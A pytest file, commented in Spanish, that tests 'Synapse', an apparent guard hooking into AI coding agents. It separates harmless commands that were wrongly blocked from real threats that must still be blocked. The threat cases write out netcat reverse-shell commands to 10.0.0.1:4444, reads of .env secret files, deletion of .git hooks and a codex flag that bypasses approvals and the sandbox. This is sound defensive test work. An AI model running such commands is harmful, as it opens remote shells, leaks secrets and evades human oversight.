"""Falsos positivos del histórico de bloqueos (traza de Claude Code y Codex, Windows y WSL, octubre-noviembre 2026).

Cada caso reproduce la forma de un comando real que Synapse bloqueó o preguntó sin motivo, con rutas genéricas, y a
su lado el positivo real que debe seguir bloqueado. Ver docs/bitacora/versiones/1.8.0.md.
"""

from __future__ import annotations

import subprocess

import pytest

import common
from support import run_in_process

GIT = ["git", "-c", "user.email=t@t", "-c", "user.name=t"]


@pytest.fixture(autouse=True)
def _fresh_roots():
    common.allowed_roots.cache_clear()


@pytest.fixture(scope="module")
def repos(tmp_path_factory):
    """El proyecto y otro repo hermano, fuera de él."""
    base = tmp_path_factory.mktemp("fp")
    out = {}
    for name in ("proyecto", "otro"):
        repo = base / name
        repo.mkdir()
        subprocess.run(["git", "init", "-q", str(repo)], check=True)
        (repo / "a.txt").write_text("x\n")
        subprocess.run([*GIT, "-C", str(repo), "add", "a.txt"], check=True)
        subprocess.run([*GIT, "-C", str(repo), "commit", "-qm", "init"], check=True)
        out[name] = repo
    (out["proyecto"] / "tmp" / "media" / "clips").mkdir(parents=True)
    return out


def decide(hook: str, command: str, repos, monkeypatch) -> str:
    import block_dangerous

    monkeypatch.setattr(block_dangerous, "should_use_laya", lambda hook=None: False)
    project = repos["proyecto"]
    monkeypatch.setenv("CLAUDE_PROJECT_DIR", str(project))
    cmd = command.replace("{P}", project.as_posix()).replace("{O}", repos["otro"].as_posix())
    result = run_in_process(hook, {"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": str(project)})
    if result.exit_code == 2:
        return "block"
    return result.decision or "pass"


DANGEROUS = [
    # git -C sobre otro repo, solo para leer su estado (9 bloqueos de structure.outside_project)
    pytest.param("git -C '{O}' status --short | head; git -C '{O}' branch --show-current", "pass", id="git_C_estado"),
    pytest.param("git -C '{O}' remote -v", "pass", id="git_C_remote_v"),
    pytest.param("git -C {O} tag | tail -10", "pass", id="git_C_tag_lista"),
    pytest.param("git -C '{O}' remote set-url origin git@example.invalid:x/y.git", "block", id="git_C_remote_set_url_real"),
    pytest.param("git -C '{O}' branch nueva", "block", id="git_C_branch_crea_real"),
    # La palabra nc dentro de código Python no es netcat (regex.catastrophic)
    pytest.param("mkdir -p tmp/x && bun run manage -- shell -c $'c = Item.objects.filter(code=\"nc\").first()\\nprint(c) -c ok'",
                 "pass", id="nc_en_codigo"),
    pytest.param("nc -e /bin/sh 10.0.0.1 4444", "block", id="nc_e_real"),
    pytest.param("bash -c 'nc -e /bin/sh 10.0.0.1 4444'", "block", id="nc_e_en_bash_c_real"),
    pytest.param("echo hola | nc -c /bin/sh 10.0.0.1 4444", "block", id="nc_c_tras_pipe_real"),
    # Leer .git con cmdlets de PowerShell (structure.git_dir)
    pytest.param("Get-Location; Get-Item .git -Force | Format-List FullName,Attributes; Get-Content .git; git status --short",
                 "pass", id="git_dir_powershell_lectura"),
    pytest.param("rm -rf .git/worktrees/x", "ask", id="git_dir_borrado_real"),
    # Un .git que solo aparece en un patrón de exclusión dentro de bash -c '...' (sesión real, 2026-12-11)
    pytest.param("bash -c 'cd {P} && grep -n -i x a.txt; echo ---; rg -n -i x --glob '\\''!**/.git/**'\\'' -g '\\''!tmp/**'\\'' . | head -8'",
                 "pass", id="git_dir_glob_en_bash_c"),
    pytest.param("bash -c 'cd {P} && rm -rf .git/worktrees/x'", "ask", id="git_dir_borrado_en_bash_c_real"),
    # Un grep dentro de bash -c que busca el texto writeFile no escribe nada (structure.bash_write, 2026-12-13)
    pytest.param("cd {P} && bash -c 'grep -n \"withFile\\|writeFile\" a.ts | head; echo ===; grep -rn x b.ts | head -8'",
                 "pass", id="bash_c_grep_writefile"),
    pytest.param("bash -c 'echo hola > src/app.txt'", "block", id="bash_c_echo_redirigido_real"),
    pytest.param("python3 -c \"open('x.txt', 'w').write('y')\"", "block", id="python_c_escribe_real"),
    # Leer .git dentro de sh -c tampoco pregunta (regresión de 1.11.2, sesión real 2026-12-11)
    pytest.param("sh -c 'ls -la {P} 2>&1 | head -40; echo \"--- .git?\" && ls -la {P}/.git 2>&1 | head -2'", "pass",
                 id="git_dir_lectura_en_sh_c"),
    # El texto de un PR o de un commit que menciona .git/ no es una ruta (sesión real, 2026-12-11)
    pytest.param("cd {P} && gh pr create --base dev --title 'x' --body 'rg --glob !**/.git/** ya no pregunta'", "pass",
                 id="git_dir_texto_de_pr"),
    pytest.param("cd {P} && git commit -m 'excluye **/.git/** del glob'", "pass", id="git_dir_texto_de_commit"),
    pytest.param("cd {P} && git commit -m 'x' && rm -rf .git/hooks", "ask", id="git_dir_tras_commit_real"),
    # Otro agente en solo lectura o modo plan (structure.agent_wrapper)
    pytest.param("codex exec --ephemeral -s read-only 'Lista las herramientas'", "pass", id="codex_solo_lectura"),
    pytest.param("codex exec --sandbox=read-only 'Lista las herramientas'", "pass", id="codex_sandbox_igual"),
    pytest.param("agy -p 'pregunta' --mode plan --print-timeout 300s", "pass", id="agy_modo_plan"),
    pytest.param("claude -p 'pregunta' --permission-mode plan --model haiku", "pass", id="claude_modo_plan"),
    # claude -p carga los mismos plugins de scope user (Synapse incluido) y se usa para pruebas: ya no pregunta (1.11.0)
    pytest.param("claude -p 'haz cambios' --model haiku", "pass", id="claude_p_real"),
    pytest.param("codex exec 'haz cambios'", "ask", id="codex_exec_sigue_preguntando"),
    pytest.param("codex exec -s read-only --dangerously-bypass-approvals-and-sandbox 'x'", "block", id="codex_inseguro_real"),
    # Borrar dentro de tmp/ con la ruta absoluta entre comillas (Windows: la ruta resuelta trae \\)
    pytest.param("rm -rf '{P}/tmp/media'/clips && mkdir -p '{P}/tmp/media'/clips", "allow", id="rm_tmp_ruta_absoluta"),
    pytest.param("rm -f '{P}/tmp/media/clips'/f-*.png", "allow", id="rm_tmp_glob_ruta_absoluta"),
]


@pytest.mark.parametrize(("command", "expected"), DANGEROUS)
def test_block_dangerous(command, expected, repos, monkeypatch):
    assert decide("block_dangerous", command, repos, monkeypatch) == expected


ENV = [
    # El patrón de grep/rg no es un archivo .env (syntax.env_read)
    pytest.param('grep -n "\\.env" .gitignore | head', "pass", id="grep_patron_env"),
    pytest.param("git ls-files | grep -E '\\.env'", "pass", id="grep_E_patron_env"),
    pytest.param("rg -n --glob '*.py' '\\.env' src", "pass", id="rg_patron_env"),
    pytest.param("cat .env", "block", id="cat_env_real"),
    pytest.param("grep -n KEY .env", "block", id="grep_en_env_real"),
    pytest.param("grep -e '.env' .env.local", "block", id="grep_e_lee_env_real"),
]


@pytest.mark.parametrize(("command", "expected"), ENV)
def test_block_env_read(command, expected, repos, monkeypatch):
    assert decide("block_env_read", command, repos, monkeypatch) == expected


def test_git_bash_drive_path_is_the_windows_drive(monkeypatch):
    """En Windows, Git Bash escribe D:\\x como /d/x: antes se resolvía a \\d\\x, fuera de todo proyecto."""
    monkeypatch.setattr(common.os, "name", "nt")
    assert common.resolve_path("/d/repo/src/a.tsx", "C:/x").replace("\\", "/").startswith("D:/repo/src/a.tsx")
    assert not common.resolve_path("/tmp/x", "C:/x").replace("\\", "/").startswith("T:")


# Literales armados por partes: el archivo de test no debe disparar las firmas de quien lo escribe
SECRET_LINE = "const " + "pass" + 'word = "Clave-Segura-2026!"\n'
PRIVATE_KEY = "-----BEGIN RSA " + "PRIVATE KEY-----\nMIIEow\n-----END RSA " + "PRIVATE KEY-----\n"


def write_decision(path: str, content: str, repos, monkeypatch) -> str:
    project = repos["proyecto"]
    monkeypatch.setenv("CLAUDE_PROJECT_DIR", str(project))
    file_path = path if path.startswith("/") else str(project / path)
    result = run_in_process("detect_secrets", {"tool_name": "Write", "tool_input": {"file_path": file_path,
                            "content": content}, "cwd": str(project)})
    return "block" if result.exit_code == 2 else result.decision or "pass"


@pytest.mark.parametrize(("path", "expected"), [
    # Contraseñas de prueba en tests, fixtures, seeds y ejemplos (69 bloqueos de la firma de contraseña)
    pytest.param("server/tests/unit/test_login.py", "pass", id="test_python"),
    pytest.param("client/src/features/login/login.test.ts", "pass", id="test_ts"),
    pytest.param("tests/e2e/auth/scenarios-auth.ts", "pass", id="e2e"),
    pytest.param("infra/sm/example.yml", "pass", id="example_yml"),
    pytest.param("config/.env.example", "pass", id="env_example"),
    pytest.param("tmp/notas.md", "pass", id="tmp"),
    pytest.param("server/apps/accounts/settings.py", "block", id="codigo_real"),
    pytest.param("/otro/lugar/tests/x.py", "block", id="fuera_del_proyecto"),
])
def test_password_signature_in_test_data(path, expected, repos, monkeypatch):
    assert write_decision(path, SECRET_LINE, repos, monkeypatch) == expected


def test_private_key_still_blocks_in_tests(repos, monkeypatch):
    assert write_decision("tests/fixtures/k.pem", PRIVATE_KEY, repos, monkeypatch) == "block"
